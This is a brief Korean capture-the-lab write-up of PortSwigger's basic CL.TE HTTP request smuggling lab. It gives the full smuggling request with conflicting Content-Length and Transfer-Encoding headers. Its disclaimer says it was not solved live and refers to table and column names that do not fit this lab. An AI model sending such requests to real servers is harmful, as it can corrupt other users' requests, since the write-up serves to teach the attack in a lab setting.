# HTTP 요청 스머글링: 기본 CL.TE 취약점

- 원문: [Lab](https://portswigger.net/web-security/request-smuggling/lab-basic-cl-te)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

기본 CL.TE 취약점 익히기.

## 풀이

```
POST / HTTP/1.1
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

남은 `G`가 다음 요청 앞에 붙어 오류를 만든다.

## 포인트

- 가장 기본 CL.TE 형태.
